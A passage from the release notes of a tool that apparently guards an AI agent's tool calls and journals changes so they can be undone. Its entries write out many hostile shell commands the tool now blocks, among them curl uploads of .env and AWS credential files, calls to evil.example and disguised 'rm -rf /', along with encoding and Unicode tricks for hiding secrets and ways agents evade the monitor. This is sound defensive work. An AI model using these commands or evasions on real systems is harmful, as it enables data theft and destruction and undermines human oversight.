- 306 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.45 - 2026-12-19

Postgres drop-undo now restores the table owner. A recreated
table used to come back owned by the adapter connection's role,
so owner-implicit privileges silently moved to whoever ran
txguard, and rollback still claimed a hash-identical restore.
The owner is captured with the schema (so a concurrent human
owner change is a hash mismatch, never silently reversed) and
handed back after the dependents and sequence advance, which
need the adapter to still own the table. Handing ownership over
needs membership in the owner role or superuser; where the
adapter cannot, the table stays adapter-owned and the mismatch
is reported instead of claimed.

- 303 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.44 - 2026-12-19

Postgres rollback now covers sequences a column defaults from but
does not own (a shared or hand-rolled sequence, pg_depend deptype
'n', where the dependency direction flips: the column depends on
the sequence). Before, restoring a deleted row under an explicit
id left such a sequence behind the data, so the next default
insert could collide with the restored row, and dropping the
table then the sequence left rollback recreating a table whose
`nextval(...)` default pointed at a sequence that no longer
existed. Non-owned sequences are now captured with the schema,
recreated only if gone by rollback time, advanced past the
largest restored value like owned ones, and never claimed as
owned, so a later DROP TABLE cannot destroy a shared sequence
for the other tables defaulting from it.

Read-only queries outside a mutation now commit their
transaction: a snapshot read left open held ACCESS SHARE locks
that blocked another connection's DROP TABLE / DROP SEQUENCE
indefinitely (the live test for this release hung on it).

- 300 tests (5 new: 4 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.43 - 2026-12-19

Postgres drop-undo now restores owned sequences. A serial or
identity column's sequence dies with its table, so rollback
recreating the table hit a `nextval(...)` default pointing at a
sequence that no longer existed and failed; an identity column
also came back as a plain integer with no generation at all, and
restoring a deleted row under an explicit id left its sequence
behind the data, so the next default insert could collide with
the restored row. Owned sequences (definition and position) and
identity generation are now captured whenever a table is seen;
drop-undo recreates the sequence before the table and relinks it
to its column, and every restore advances a sequence past the
largest restored value in its column, never backwards. The
sequence definition is part of canonical state, the volatile
position is not, so a sequence a human dropped or redefined
concurrently reports a hash mismatch while ordinary default
inserts do not.

- 295 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.42 - 2026-12-19

Postgres drop-undo now restores row security and grants, the last
named schema gap. Dropping a table destroyed its row-security
flags, policies, and table and column grants, and rollback
recreated it readable by everyone the policy kept out while still
reporting hash-identical; a human policy drop, grant revoke, or
RLS disable was likewise invisible (both reproduced). Enabled /
forced flags, every policy (permissive or restrictive, command,
roles including PUBLIC, USING and WITH CHECK expressions), and
table and column grants with grant option are now captured from
pg_catalog whenever a table is seen, are part of the canonical
state, and are recreated after the rows under savepoints, so a
forced policy cannot filter the restore itself and a human
security change reports a hash mismatch instead of being silently
reversed. The grantor of a grant is not preserved, and the
recreated table's owner is the adapter connection's role.

- 292 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.41 - 2026-12-19

Postgres drop-undo now restores the table's dependents, closing
the gap SQLite closed in 0.21.38. Dropping a table destroyed its
indexes, foreign-key / check / unique constraints, and triggers,
and rollback recreated only columns and the primary key while
still reporting hash-identical (reproduced). Dependent DDL is now
captured from pg_catalog whenever a table is seen and recreated
after its rows, so a trigger does not fire on the restore itself;
each dependent runs under a savepoint, so one that cannot be
recreated (concurrent rows violate a unique index, a referenced
parent is still missing) is left absent and reported as a hash
mismatch, and a dependent a human dropped concurrently is not
silently reversed. Row security and grants are still not restored.

## 0.21.40 - 2026-12-19

Postgres rollback now restores child rows a foreign-key cascade
took with the parent, closing the gap SQLite closed in 0.21.39.
Deleting a parent row cascaded into child tables (ON DELETE
CASCADE removed child and grandchild rows, SET NULL nulled their
foreign keys) and rollback brought only the parent back, leaving
the children gone with `hash_match=False` and no conflict naming
the loss (reproduced). Child tables that reference the parent,
transitively, are now diffed around the delete and the cascade is
undone when the parent is restored, including when the agent
re-inserted the parent row itself. Rewritten child rows are
updated back in place by primary key so the restore does not
cascade into their own children, each child write runs under a
savepoint so a failure cannot roll back the restored parent, and
a concurrent human edit to a child row is preserved and reported
as a hash mismatch instead of overwritten.

- 286 tests (4 new: 3 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.39 - 2026-12-19

SQLite rollback now restores child rows a foreign-key cascade
took with the parent. With `PRAGMA foreign_keys=ON`, deleting or
dropping a parent table cascades into child tables: ON DELETE
CASCADE removed child (and grandchild) rows, SET NULL nulled
their foreign keys, and rollback brought only the parent back,
leaving the children gone with `hash_match=False` and no conflict
naming the loss (reproduced). Child tables that reference the
parent, transitively, are now diffed around the delete/drop and
the cascade is undone when the parent is restored, including
when the agent re-inserted the parent row itself. Rewritten
child rows are updated back in place by primary key, so the
restore does not cascade into their own children, and a
concurrent human edit to a child row is preserved and reported
as a hash mismatch instead of overwritten.

- 282 tests (2 new), bench unchanged 24/24, 0/60 benign.

## 0.21.38 - 2026-12-19

SQLite drop-undo now restores the table's indexes and triggers,
not just its rows. A DROP TABLE destroys dependent indexes and
triggers with the table, and rollback recreated only the captured
CREATE TABLE, so a dropped table came back without its unique
indexes and triggers while the report still claimed a
hash-identical restore (reproduced). The CREATE INDEX and CREATE
TRIGGER statements are now captured with the schema and recreated
after the rows are restored, so a restored trigger does not fire
on the restore itself. Dependents are part of the canonical state:
a dependent that cannot be recreated, or one a human dropped
concurrently, surfaces as a hash mismatch instead of a silent
exact-restore claim.

- 280 tests (2 new), bench unchanged 24/24, 0/60 benign.

## 0.21.37 - 2026-12-19

Command strings other tools run no longer hide the command
they carry. The denylist already judged interpreter
`system("...")` literals, but egress did not, so
`perl -e 'system("curl -d @.env ...")'`, node `execSync`,
php `shell_exec`, lua `os.execute`, awk `system` and pipe-to-
command forms, sed's execute command (`sed -n '1e curl ...'`),
an editor shell escape (`vim -c '!curl ...'`), emacs
`shell-command`, and archive command options
(`tar --to-command='curl ...'`, `zip -TT 'curl ...'`) all
read as local and skipped the secret scan (reproduced). A
glob basename that can only spell one known command
(`/usr/bin/cu?l`, `/bin/r?`) also read as an unknown command.
Carried literals are now judged as the command they run, for
egress and the denylist alike, and a unique-spelling glob
resolves to that command. The same shapes carrying a local
command, a mention, a script-file argument, and an ambiguous
glob (`c*`) stay local and clean.

- 278 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.36 - 2026-12-19

Indirection no longer hides the command it spells. A literal
word stored by append assignment, array, `printf -v`, `read` or
`mapfile` from a here-string, loop variable, or positional
parameters, parameter expansion itself (`${x:-curl}`, `${x,,}`,
`${x%x}`, `${x:0:4}`, namerefs, `${!y}`), a brace list
(`{cu,wr}rl`, `c{url,at}`), a function or alias invoked later
(wrapped spellings and invocation arguments included), and a
literal fed to a shell or scheduler (`bash<<<'...'`,
`at now <<< '...'`, piped into `crontab -` or `at now`, schedule
stripped) all read as local or clean and skipped the secret
scan and the denylist (reproduced). Literal values spelled in
the same command now expand before command-position matching,
and invoked or scheduled bodies are judged as the command they
run. The same indirection around a local command, a definition
that is never invoked, and a mention stay local and clean.

- 277 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.35 - 2026-12-19

Wrapper prefixes no longer hide the command they run. Command
position is not always the first word, and every shape that
moved it read as local or clean: a combined wrapper cluster
ending in a value flag (`sudo -nu root curl -d @.env ...`,
`xargs -0n 1 curl ...`), an abbreviated long wrapper option
(`sudo --us root curl ...`, `timeout --sig KILL 5 curl ...`),
wrappers the list did not name (`torsocks`, `chrt -f 99`,
`bwrap --ro-bind / /`, `firejail --private`, `xvfb-run -a`),
a control keyword (`if curl ...; then`), a leading
redirection (`>/tmp/log curl ...`, `</dev/null curl ...`,
`>/tmp/log 2>&1 curl ...`), `env - curl ...`, and
nested-string clusters (`script -qc '...'`, `env -iS '...'`,
`runuser -lc '...'`, `sg docker -c '...'`) all skipped the
secret scan and the denylist (reproduced). Wrapper flag
stripping now walks combined clusters, accepts abbreviated
long options where the parser does (never when the
abbreviation also prefixes a boolean flag), knows the extra
wrappers and bwrap's two-value bind options, and command
position skips keywords and leading redirections. The same
prefixes around a local command stay local, a command word
used as a flag value (`sudo -nu curl ls`) is not the command,
and lookup/edit/list modes that name a command without
running it (`command -v curl`, `sudo -e curl`, `sudo -l curl`,
`chrt -p 99 1234`) no longer false-flag.

- 276 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.34 - 2026-12-19

Global options no longer hide a subcommand from the shell
rules. Every subcommand check read the first argument, so
`git -C repo push`, `kubectl -n prod apply`,
`aws --profile prod s3 cp .env s3://...`,
`docker --context prod exec box curl ...`, and
`git -C repo push --force` all read as local or clean and
skipped the secret scan and the force-push denylist
(reproduced). Leading global options are now stripped before
subcommand matching across the publish, deploy, tunnel,
backup, broker, container-exec, and remote-fetch shapes,
including attached values (`-nprod`), combined clusters
(`git -pC repo push`), and the abbreviated long options git,
pip, and aws accept (`git --git-d .git push`). A subcommand
word used as a flag value or a pathspec (`git -C push status`,
`git log push`) stays local, as do the same tools running a
local subcommand.

- 275 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.33 - 2026-12-19

Punctuation-chunked encodings no longer slip the secret
scan. Whitespace-wrapped base64 already joined, but the same
base64/base32 chunks joined by a dot, colon, dash, comma,
pipe, semicolon, underscore, or slash survived every view,
and hex pairs joined by dot, underscore, slash, pipe, or
semicolon were not read as hex at all, so a credential in
any of those forms passed shaped and known-value alike
(reproduced). Equal-length chunks now join before decoding,
separated hex pairs and punctuation-joined xxd groups decode
at an eight-pair floor, and a decoding still needs strict
printable text plus a secret shape to convict. MAC addresses,
hostnames, paths, dotted prose, and benign fingerprints stay
allowed.

- 274 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.32 - 2026-12-19

Remaining UTS #39 confusables no longer slip the secret
scan. Past the Cyrillic/Greek, enclosed, and Cherokee/Lisu
rounds, Unicode's confusables data still held lookalikes
for nearly every credential character (Canadian Aboriginal,
Runic, Armenian, Coptic, Vai, mathematical variants, and
more), and a credential rewritten in them passed the scan,
shaped and known-value alike. The fold table now carries
every remaining single-character ASCII mapping from that
data (735 entries, generated, not hand guesses). Ordinary
math notation, box drawing, and Canadian Aboriginal text
stay allowed.

- 273 tests (confusable test extended), bench unchanged
  24/24, 0/60 benign.

## 0.21.31 - 2026-12-19

Cherokee and Lisu letters no longer slip the secret scan.
Reproduced as allowed before: a credential written in
Cherokee or Lisu lookalikes passed the scan, shaped and
known-value alike, because both scripts are systematic
Latin lookalikes with no NFKD decomposition. The fold
table now carries the single-character ASCII mappings for
those blocks from Unicode's UTS #39 confusables data.
Ordinary Cherokee and Lisu prose stays allowed.

- 273 tests (confusable test extended), bench unchanged
  24/24, 0/60 benign.

## 0.21.30 - 2026-12-19

Enclosed supplement letters no longer slip the secret scan.
Reproduced as allowed before: a credential written in
negative circled, negative squared, or regional indicator
letters passed the scan, shaped and known-value alike,
because those Enclosed Alphanumeric Supplement blocks carry
no NFKD decomposition, unlike circled and squared forms,
which fold. The systematic A-Z ranges now fold in the
homoglyph table, plus crossed P and squared small d. Flag
emoji and ordinary enclosed symbols stay allowed.

- 273 tests (confusable test extended), bench unchanged
  24/24, 0/60 benign.

## 0.21.29 - 2026-12-19

Lunate sigma no longer slips the Unicode confusable fold.
Reproduced as allowed before: a secret written with U+03F2
(rendering as c) passed the scan, because the fold ran NFKD
before the homoglyph table and NFKD rewrites lunate sigma to
final sigma, which no table entry matches; capital lunate
sigma U+03F9 (rendering as C) was missing from the table
entirely. Now the table runs before NFKD and covers both
forms, shaped and known-value alike. Ordinary Greek prose
stays allowed.

- 273 tests (confusable test extended), bench unchanged
  24/24, 0/60 benign.

## 0.21.28 - 2026-12-19

Unicode confusables are folded before the secret scan.
Reproduced as allowed before: Cyrillic and Greek homoglyphs
(a Cyrillic к in `sк-...`, a Greek Α in `ΑKIA...`), combining
marks and variation selectors between characters, invisible
tag characters (U+E0020-U+E007E) spelling the whole secret, a
Unicode minus standing in for the dash, and accented letters
all passed the secret scan, because NFKC folds neither across
scripts nor accents to their base letter. Now the folded
candidate uses NFKD plus a Cyrillic/Greek homoglyph table,
drops combining and format characters, and decodes tag
characters back to the ASCII they hide. Ordinary Russian,
Greek, and accented prose stays allowed.

- 273 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.27 - 2026-12-19

Shift and legacy encodings of a secret are scanned too.
Reproduced as allowed before: Caesar shifts other than ROT13,
Atbash, base45, and uuencoded forms of a shaped secret all
passed the secret scan, as did shapeless known values in those
forms. Now every Caesar shift and Atbash is tried on
credential-shaped tokens, base45 and uuencoded blocks decode
to candidates, and known values match under every shift.
Shifted candidates must clear stricter shapes (key-length
mixed-case body), since some benign prefix always shifts to
`sk-`; short benign ids, uppercase prose, and QR-style
payloads stay allowed.

- 272 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.26 - 2026-12-18

Byte-list and mail encodings of a secret are scanned too.
Reproduced as allowed before: quoted-printable
(`=73=6B=2D...`), decimal byte lists (`115,107,45,...`, space
separated, `String.fromCharCode(...)`, JSON byte arrays), octal
and binary byte lists, `0x`-prefixed hex byte lists, CSS escapes
(`\73 \6b \2d ...`), and base58 all slipped past the secret
shape scan and the known-value check. Now those forms decode to
candidates scanned for the same shapes and known values, ahead of
the generic token decoders so a binary list cannot fill the
candidate cap with garbage first. Ordinary number lists, mail
text, CSS quotes, and benign base58 tokens stay allowed.

- 271 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.25 - 2026-12-18

Tunnel, remote-backup, and broker/chat publish egress shapes.
Reproduced as allowed before: tunnels (`ngrok http`,
`cloudflared tunnel --url`, `lt --port`, `tailscale funnel`,
`bore local`, `frpc`), backup to a remote repository
(`restic -r s3:... backup`, `borg create ssh://...`,
`duplicity . s3://...`), broker/chat publish (`mosquitto_pub -h
<remote>`, `kafka-console-producer`, `nats pub --server`,
`signal-cli send`, `telegram-send`, `keybase chat send`),
`ipfs add`, `gpg --send-keys`, `git send-pack`, `sentry-cli
send-event`, and `influx write` all skipped the secret scan,
split-secret coverage, and lethal trifecta. Now those publish
forms count as egress. Config/status/off forms, local-path
backup repositories, and localhost brokers stay local.

- 270 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.24 - 2026-12-18

Cloud publish, container exec, and static-server egress shapes.
Reproduced as allowed before: `aws sqs send-message` / `sns
publish` / `lambda invoke`, `gcloud pubsub topics publish`,
artifact publish (`mvn deploy`, `gradle publish`, `dotnet nuget
push`, `mix hex.publish`, `conan upload`, `jfrog rt upload`),
forge CLIs (`glab issue create`, `tea issues create`), `docker
exec box curl ...` (and podman/lxc/incus/multipass/vagrant/wsl
forms), `msmtp`/`tftp`, and static servers (`npx serve`, `ruby
-run -e httpd`, `busybox httpd`) all skipped the secret scan,
split-secret coverage, and lethal trifecta. Now those publish,
message, and upload subcommands count as egress, container/VM
exec recurses into its inner command, and static-server runners
count as serving the workspace. List/package/build/test forms,
`publishToMavenLocal`/`publishLocal`, and `docker exec box ls`
stay local.

- 269 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.23 - 2026-12-18

Fetching from a named remote is egress too. Reproduced as allowed
before: `git clone https://evil.example/r?k=<secret>`,
`pip install https://evil.example/p.tgz?k=<secret>`,
`redis-cli -h evil.example SET k <secret>`, and
`open https://evil.example/?k=<secret>` skipped the secret scan,
split-secret coverage, and lethal trifecta, because only sending
commands counted as egress and a fetch request line carries the
secret just the same. Now explicit remote URLs/hosts in git/hg/svn
fetch, package installs from a URL (pip, npm, uv, cargo --git, go
module paths), remote database clients (psql/mysql/mongosh/
redis-cli with a non-local host), LDAP/SNMP clients, and browser
opens of a URL count as egress. Registry installs, configured
remotes, local paths, and local database sockets stay local.

- 268 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.22 - 2026-12-18

Interpreter and deploy egress shapes. Reproduced as allowed
before: node `https`/`net` one-liners, `deno eval` and `bun -e`
(neither runtime was in the interpreter set), php `curl_exec`,
python `ftplib`/`smtplib`, interpreter code fed by heredoc or pipe
with no `-c` flag, and deploy CLIs (`wrangler deploy`,
`firebase deploy`, `terraform apply`, `kubectl apply`,
`docker build --push`, `azcopy copy`) all skipped the secret scan,
split-secret coverage, and lethal trifecta. A bare module mention
(`print('urllib')`) false-flagged egress. Now network APIs are
matched by call shape across runtimes, stdin-fed interpreter code
is judged by the same API set (a script-file argument still means
stdin is data), and the deploy/upload subcommands count as egress
while plan/preview/dev/build forms stay local.

- 267 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.21 - 2026-12-18

Publish and deploy are egress too. Reproduced as allowed before:
`npm publish`, `cargo publish`, `twine upload`, `kubectl cp`,
cloud-storage uploads, and deploy CLIs skipped the secret scan,
split-secret coverage, and lethal trifecta, and credential files
beyond `.env` were not credential sources, so `curl -d @.npmrc`,
`@.netrc`, `@server.key`, `@~/.kube/config`, and
`@~/.docker/config.json` carried tokens with no literal secret to
scan. Now package-publish, registry-push, cloud-upload, deploy,
and `kubectl cp`/`exec` subcommands count as egress (install,
build, and test subcommands of the same tools stay local), HTTP
clients and DNS lookups (`http`, `grpcurl`, `getent hosts`) and
local file servers (`python3 -m http.server`, `php -S`) count
too, and the credential-file set covers `.npmrc`, `.netrc`,
`.pypirc`, `.git-credentials`, `.terraformrc`, `.vault-token`,
kube/docker config, and `*.key`/`*.p12`/`*.pfx`/`*.tfvars`.
Download destinations, templates, and public keys stay clean.

- 266 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.20 - 2026-12-18

Shell egress is egress. Reproduced as allowed before: the shell
tool was not marked egress, so `curl -d <secret> ...`, a secret in
`gh api` flags, a DNS query name, and a socket one-liner all skipped
the secret scan, split-secret coverage, and lethal trifecta that an
egress tool gets, and `curl -d @.env`, `cat ~/.aws/credentials |
curl -d @-`, an environment dump piped to nc, and
`$AWS_SECRET_ACCESS_KEY` in the payload carried credentials with no
literal secret to scan. Now a network stage inside a shell command
(curl/wget, gh publishing subcommands, git push, dig/nslookup, ssh,
scp/rsync, mail, cloud/docker uploads, openssl s_client, /dev/tcp,
interpreter network APIs, nested bash -c/eval/substitution forms)
makes the whole command egress for every check, and a credential
source in the payload blocks as secret egress. Command-position
matching keeps mentions (`grep curl docs/`), plain downloads,
template fetches, and download destinations allowed. A script file
that opens its own sockets is still not analyzed, like the
interpreter delete rules.

- 265 tests (4 new), bench unchanged 24/24, 0/60 benign.

## 0.21.19 - 2026-12-18

MCP proxy protocol shapes. Reproduced before: a `tools/call` sent
as a notification (no id) was forwarded with no firewall check at
all, an error result skipped taint and secret learning (and an
egress error carrying a secret reached the client), a second
request reusing a pending id overwrote the first request's
bookkeeping, malformed `params` or `annotations` crashed a pump,
annotations were not pinned so a quiet flip to `readOnlyHint`
slipped a tool past freeze, and a duplicate tool entry in one
`tools/list` cleared the rug-pull block the first entry earned.
Now: notification calls are dropped, malformed calls get a
`malformed_call` error, pending-id reuse gets
`duplicate_request_id`, error results are bookkept like results
(egress errors carrying a secret are withheld), annotations are
part of the pin (tools pinned earlier with no annotations keep
their legacy hash; adding annotations later is a re-pin review),
a `destructiveHint` contradicting `readOnlyHint` stays mutating,
and duplicate tool entries block as ambiguous.

- 261 tests (4 new), bench unchanged 24/24, 0/60 benign.

## 0.21.18 - 2026-12-18

Known secrets split across egress calls. Reproduced as allowed
before: half of a password read from a private file sent in one
egress call and the other half in the next passed both times, in
plain, base64, hex, and mixed forms, because each payload was
scanned alone. The Guard now tracks which positions of each known
secret allowed egress has already revealed (fragments of 8+
characters, plain, reversed, ROT13, base64, hex, base32,
URL-encoded, and separator-stripped forms mapped back to secret
positions) and blocks the call that would leave the receiver
holding all but at most a tenth of the secret. A lone fragment and
benign text stay allowed; fragments under 8 characters per call
remain a documented limit, like encryption. Coverage is in memory
only, never logged, and kept across tasks like the secrets
themselves.

- 257 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.17 - 2026-12-18

Secret-egress scan layered-encoding coverage. Reproduced as allowed
before: a secret compressed then encoded (`gzip | base64`, zlib,
raw deflate, bz2, lzma, gzip hex), base85/ascii85-encoded, written
as octal escapes, UTF-16-encoded under base64/hex, or triple-base64
passed the egress scan in both shape and known-value form, because
decoded bytes that were not plain UTF-8 were dropped and decoding
stopped at two layers. Decoded bytes now also yield UTF-16 text and
capped decompression (1 MiB, so a zip bomb cannot expand without
bound inside the scan), base85/ascii85 words and octal escape runs
are decoded, and nesting goes three layers. Strict text decoding
keeps benign binary, compressed-log, and base85 payloads allowed.

- 256 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.16 - 2026-12-18

Shell denylist command-name resolution coverage. The command name
could be spelled through forms the normalizer did not resolve (all
reproduced as allowed before): assignment builtins
(`export X=rm; $X -rf /`, `declare -x`, `local`, `readonly`),
literal command substitution (`$(echo rm) -rf /`, backtick
`` `printf rm` ``, `$(which rm)`, `X=$(echo rm); $X -rf /`), and
the toybox multicall binary (`toybox rm -rf /`, like busybox).
`find /etc -exec rm {} +` needed no `-rf` at all: find walks the
tree and rm takes every file in it, so `-exec`/`-execdir`/`-ok`
rm or shred under a system root, home, or `../` now fires
`find_delete`, while `find /tmp/build -exec rm {} +` and pyc
cleanup stay allowed. Interpreter system-file deletes also cover
node `unlinkSync` and ruby `File.delete`. Benign controls verified
clean: `export EDITOR=vim; $EDITOR file`, `export PATH=$PATH:/opt/bin`,
`echo $(echo rm)`, `toybox ls /`.

- Shell corpus 115/115 attacks blocked, 0/78 benign controls (was
  101/101, 0/69); 255 tests, bench unchanged 24/24, 0/60 benign.

## 0.21.15 - 2026-12-18

Secret-egress scan encoding coverage. Reproduced as allowed before:
a secret with zero-width characters inserted between its characters,
written in fullwidth Unicode lookalikes, ROT13'd, base32-encoded,
written as `\uXXXX` escapes, or as HTML entities passed the egress
scan in both shape and known-value form. The decoder now also yields
NFKC-folded text with format characters dropped, ROT13 (only when a
ROT13'd secret prefix is present, so benign `fx-` ids, whose ROT13 is
an `sk-` shape, stay allowed), base32 token decodings, `\u`/`\U`
escape decodings, and HTML-entity decodings; known values are also
matched under ROT13 directly. Benign controls verified clean:
ordinary base32 text, HTML entities in prose, accented text, `fx-`
ids.

- 255 tests (1 new), bench unchanged 24/24, 0/60 benign.

## 0.21.14 - 2026-12-18

Shell denylist command-position and overwrite coverage. Grouping
and control-flow forms hid the command from the rules (all
reproduced as allowed before): `{ rm -rf /; }`, `(rm -rf /)`,
`if true; then rm -rf /; fi`, `while true; do rm -rf /; done`,
`! rm -rf /`, `builtin exec rm -rf /`, `coproc rm -rf /`, and
`parallel rm -rf ::: /`. Literal command strings fed to a shell
or scheduler are now analyzed: `bash <<< 'rm -rf /'`,
`at now <<< 'rm -rf /'`, and alias/function bodies when the name
is later invoked (`alias x='rm -rf /'; x`, `f(){ rm -rf /; }; f`;
a definition alone still runs nothing and stays allowed). Git
push refspecs force or delete without `--force`: `+main` is a
force push, `:main` and `--delete` remove the remote branch,
while `HEAD:main` stays allowed. System files can no longer be
overwritten around the redirect rule: `cp`/`mv`/`install`/`ln`
onto `/etc/passwd`, `tee -a /etc/sudoers`, `dd of=/etc/passwd`,
`sed -i` on a system file, and `>>` appends to system files all
fire; `ln -s /etc/passwd` into the cwd and installs to
`/usr/local/bin` stay allowed. Also: php's `-r` code flag gets
the same literal analysis as `-c`/`-e`, interpreter one-liners
deleting a system path by literal (`os.remove("/etc/passwd")`)
fire, `python3 <(curl ...)` counts as pipe-to-shell, and SQL
`DROP/**/DATABASE` no longer hides from the drop rule.

- Shell corpus 101/101 attacks blocked, 0/69 benign controls (was
  74/74, 0/47); 254 tests, bench unchanged 24/24, 0/60 benign.

## 0.21.13 - 2026-12-18

Shell denylist wrapper coverage: `setsid`, `ionice`, `taskset`,
`flock`, `watch`, `systemd-run`, `unshare`, `nsenter`, `chroot`,
and `runuser` prefixes no longer hide the real command from the
rules (all reproduced as allowed before), and wrapper flag values
are now per-wrapper, so `sudo -n rm -rf /` no longer slips past by
having `-n` eat the command name. Nested-string forms are analyzed
recursively: `su`/`runuser`/`flock -c '...'`, `env -S '...'`, and
`ssh host '...'`; `find -ok`/`-okdir` count like `-exec`; and
interpreter one-liners handing a literal command to a shell
(`os.system('...')`, `subprocess.run(['rm', ...])`, awk/perl/ruby
`system("...")`) have that literal analyzed, while a mere mention
in a `print` stays allowed.

- Shell corpus 74/74 attacks blocked, 0/47 benign controls (was
  55/55, 0/37); 254 tests, bench unchanged 24/24, 0/60 benign.

## 0.21.12 - 2026-12-18

Parallel calls of one tool no longer consume each other's pending
snapshots. Post-hook matching fell back to the newest pending
snapshot with the same session and tool when no tool-use id was
sent, so two parallel Writes crossed: the first call's post hook
consumed the second call's snapshot, recorded no change, and the
second call's edit was never recorded at all (reproduced). Matching
now uses the tool-use id when sent (a post hook naming its call
never steals another call's snapshot; only an id-less pre hook is a
fallback), else the target paths the post payload names, refusing
a snapshot that names other paths. The pending snapshot is claimed
under the journal lock, so a duplicate or racing post hook cannot
double-record one call.

- 254 tests (3 new: parallel Writes match by target and undo,
  mismatched tool-use id does not steal, duplicate post does not
  double-record); bench unchanged 24/24, 0/60 benign.

## 0.21.11 - 2026-12-18

A symlink planted inside the journal tree is never followed.
txguard creates `journal.jsonl`, `blobs/`, `pending/`, and the
lock file itself, so a link in any of those slots is planted
state, and every open, chmod, and write followed it (reproduced:
`blobs/` aimed at a victim directory got that directory chmodded
0700, every file inside repaired to 0600, and plaintext
before-images written there; a `journal.jsonl` link appended
journal lines into the target file and chmodded it 0600).
Recording, undo, and prune now refuse naming the link, the
permission-repair pass skips symlinked children, planted pending
snapshots are never read, and `txguard doctor` fails on a tree
link. The journal root itself may still be a symlink you
configured; its children may not. Blob references get the same
treatment at undo: only the 64-hex content hashes txguard minted
are read, so a path-shaped or symlinked `before_blob` in a forged
record cannot copy bytes from outside the journal into the
workspace.

- 251 tests (3 new: blobs symlink refused with the victim tree
  untouched, journal.jsonl symlink refused with the target
  untouched and doctor failing, symlinked/path-shaped blob
  references refused at undo); bench unchanged 24/24, 0/60
  benign.

## 0.21.10 - 2026-12-18

The shell manifest no longer skips the git control surface. It
never descends into `.git` objects or refs (they churn on every
ordinary git command), but that also made persistence invisible
(reproduced: a shell call planting `.git/hooks/pre-commit` and
rewriting `.git/config` with `core.hooksPath` recorded zero
changes). The manifest now journals `.git/config`,
`config.worktree`, `hooks/` entries, and `info/attributes` for
every repo in the workspace, plus the same surface of submodule
gitdirs under `.git/modules/`, so planting a hook or redirecting
hooksPath is recorded and undoable. A symlinked `.git` or
`hooks/` directory is recorded as a link only, never followed
outside the workspace. Ordinary git churn (objects, refs, index)
still records nothing. Note the config before-image joins the
journal blobs, plaintext and owner-only like every other blob;
a credential embedded in a remote URL is in there too.

- 248 tests (4 new: planted hook + hooksPath recorded and
  undone, ordinary git churn unrecorded, submodule gitdir
  surface, symlinked hooks dir not followed); bench unchanged
  24/24, 0/60 benign.

## 0.21.9 - 2026-12-18

Undo no longer acts through a swapped parent directory. The
conflict checks snapshot a path as it resolves when undo runs, so
replacing a recorded file's parent directory with a symlink to
elsewhere (and planting a file matching the after-state) passed
every check and the restore landed in the link target, outside
the workspace (reproduced: undo rewrote a file in a victim
directory and reported clean). Each change now records where its
parent directory resolved before the tool ran, and undo refuses,
naming both resolutions, when the parent resolves somewhere else
now. `--force` overrides conflicts, never this. A parent symlink
that was already there at record time resolves the same and
still undoes, and legacy entries without the field refuse a
symlinked ancestor below the recorded workspace.

- 244 tests (4 new: swapped parent on modify and on create,
  pre-existing symlinked parent still undoes, legacy entry under
  a symlinked parent); bench unchanged 24/24, 0/60 benign.

## 0.21.8 - 2026-12-18

The recorder no longer journals its own state. A tool call aimed
at `journal.jsonl`, a blob, or a pending snapshot inside the
journal root previously stored a before-image of the journal in
the journal (reproduced: an agent truncating `journal.jsonl` was
recorded as an ordinary change), and undoing such an entry would
rewrite recorder state: an old journal restored over newer
entries erases history into a prefix that still verifies. Targets
inside the journal root are now dropped at record time (a call
touching only the journal records an empty entry, not a workspace
manifest), pending snapshots naming recorder files produce no
changes, and `undo` refuses legacy changes inside the root. A
symlink elsewhere pointing into the root is still journaled as a
link, with writes through it recorded as not undoable.

- 240 tests (3 new: journal-targeting call records no change and
  stores no journal blob, mixed targets journal only the
  workspace file, forced undo of a legacy own-state change
  refused); bench unchanged 24/24, 0/60 benign.

## 0.21.7 - 2026-12-18

`undo` and `prune` now verify the journal hash chain before
acting and refuse on a break, naming the first broken line.
Before this, tamper evidence was advisory: a record edited to
point at an unrelated file (chain broken, `doctor` would say so)
still drove `undo` to delete that file, and `prune` re-chained
the edited journal into one that verifies, laundering the edit.
`--force` overrides conflicts, never this; recording stays exempt
because hooks never block the agent and appending cannot hide an
earlier break. A refused journal is inspected and repaired by
hand, then undo/prune work again. Legacy pre-chain journals still
verify and undo as before.

- 237 tests (3 new: forced undo refusal, prune refusal without
  re-chaining, CLI exit 2 for both); bench unchanged 24/24,
  0/60 benign.

## 0.21.6 - 2026-12-18

`uninstall --purge-journal` no longer deletes a directory just
because it contains a `journal.jsonl` or a `blobs/` folder.
`TXGUARD_HOME` is user-set, so a typo or stale export could aim
the purge at a real directory and `rmtree` everything in it
(reproduced: an unrelated file beside a lookalike journal was
deleted). Purge now requires real journal structure and refuses,
naming the strangers, when the root contains any top-level entry
txguard did not create, when a journal child is a symlink, or
when the root is home, an ancestor of home, or the filesystem
root. A refused tree can still be deleted by hand.

- 234 tests (2 new: purge refusal with unrelated files, lookalike
  without journal structure); bench unchanged 24/24, 0/60 benign.

## 0.21.5 - 2026-12-18

Journal appends are serialized across processes. Parallel tool
calls run parallel hook processes, and two post hooks appending at
once could both chain their record to the same last line, forking
